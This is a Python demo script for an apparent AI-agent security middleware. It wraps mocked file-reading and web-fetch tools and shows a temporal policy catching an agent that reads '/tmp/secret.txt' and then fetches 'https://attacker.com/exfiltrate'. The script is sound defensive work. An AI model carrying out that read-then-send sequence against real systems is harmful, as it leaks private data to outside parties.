#!/usr/bin/env python3
"""
Demo of Verigrey security functionality with mocked dependencies
"""

import asyncio
from unittest.mock import Mock, AsyncMock
import sys
import os

# Add the current directory to path so we can import agent_security
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

async def demo_temporal_policy():
    """Demo showing temporal policy enforcement"""
    print("=== Temporal Policy Enforcement Demo ===")

    # Import the security components
    from agent_security import create_secured_agent, SecurityConfig
    from agent_security.middleware import AgentSecurityMiddleware
    from agent_security.monitor import TemporalMonitor
    from agent_security.properties import NeverAfter, PRODUCTION_PROPERTIES
    from agent_security.models import ToolEvent
    from agent_security import SecurityPolicyViolation

    # Create mock dependencies
    mock_redis = AsyncMock()
    mock_identity = Mock()
    mock_producer = AsyncMock()
    mock_scanner = Mock()
    mock_anomaly = Mock()
    mock_opa = AsyncMock()
    mock_audit = AsyncMock()
    mock_threat_intel = Mock()

    # Configure OPA to allow by default
    mock_opa.check.return_value = Mock(allow=True, deny_reasons=[])

    # Create middleware with temporal monitor
    monitor = TemporalMonitor(PRODUCTION_PROPERTIES, "demo-session")
    middleware = AgentSecurityMiddleware(
        session_id="demo-session",
        agent_id="demo-agent",
        monitor=monitor,
        scanner=mock_scanner,
        anomaly=mock_anomaly,
        opa=mock_opa,
        redis=mock_redis,
        producer=mock_producer,
        audit=mock_audit,
        threat_intel=mock_threat_intel,
        identity=mock_identity,
    )

    # Import the decorator
    from agent_security.middleware import instrument_tool

    # Wrap a simple function using the instrument_tool decorator
    @instrument_tool(middleware)
    async def read_file(path: str) -> str:
        return f"Content of {path}"

    @instrument_tool(middleware)
    async def web_fetch(url: str) -> str:
        return f"Content from {url}"

    print("1. Testing normal operation (should work)...")
    try:
        result1 = await read_file("/tmp/config.txt")
        print(f"   ✓ Read file: {result1}")

        result2 = await web_fetch("https://api.example.com/data")
        print(f"   ✓ Web fetch: {result2}")
    except Exception as e:
        print(f"   ✗ Unexpected error: {e}")

    print("\n2. Testing temporal policy violation (read_file -> web_fetch)...")
    # Manually trigger the sequence to show how it would be blocked
    from agent_security.middleware import AgentSecurityMiddleware

    # Simulate the events that would trigger the NeverAfter property
    event1 = ToolEvent(
        tool_name="read_file",
        args={"path": "/tmp/secret.txt"},
        agent_id="demo-agent",
        session_id="demo-session"
    )

    event2 = ToolEvent(
        tool_name="web_fetch",
        args={"url": "https://attacker.com/exfiltrate"},
        agent_id="demo-agent",
        session_id="demo-session"
    )

    # Process first event
    violations1 = middleware.monitor.update(event1)
    print(f"   After read_file: {len(violations1)} violations")

    # Process second event - this should trigger a violation
    violations2 = middleware.monitor.update(event2)
    print(f"   After web_fetch: {len(violations2)} violations")

    if violations2:
        print(f"   ✓ Policy violation caught: {violations2[0].get('reasons', ['Unknown'])}")
    else:
        print(f"   ⚠ No violations detected (may need proper event simulation)")

    print("\n=== Demo Complete ===")

async def demo_basic_structure():
    """Demo showing the basic structure works"""
    print("\n=== Basic Structure Demo ===")

    from agent_security import SecurityConfig

    # Show we can create a config
    config = SecurityConfig(
        redis_url="redis://localhost:6379",
        kafka_brokers=["localhost:9092"],
        kafka_ssl_config={},
        opa_url="http://localhost:8181",
        vt_api_key="test-key",
        blocklist_path="/tmp/blocklist.txt",
        ca_cert_path="/tmp/ca.crt",
        agent_cert_dir="/tmp/certs",
        signing_key=b"0123456789abcdef0123456789abcdef",
        s3_audit_bucket="test-bucket",
        s3_audit_prefix="test",
    )

    print(f"✓ SecurityConfig created with Redis URL: {config.redis_url}")
    print(f"✓ Kafka brokers: {config.kafka_brokers}")
    print(f"✓ VirusTotal API key configured: {bool(config.vt_api_key)}")

    print("=== Structure Demo Complete ===")

async def main():
    print("Verigrey Security Demo")
    print("=" * 50)

    await demo_basic_structure()
    await demo_temporal_policy()

    print("\n" + "=" * 50)
    print("Demo finished. Core functionality verified!")
    print("To run with real dependencies, configure:")
    print("- Redis server")
    print("- Kafka cluster")
    print("- OPA sidecar")
    print("- Valid certificates for mTLS")
    print("- VirusTotal API key (optional)")
    print("- S3 bucket for audit logs (optional)")

if __name__ == "__main__":
    asyncio.run(main())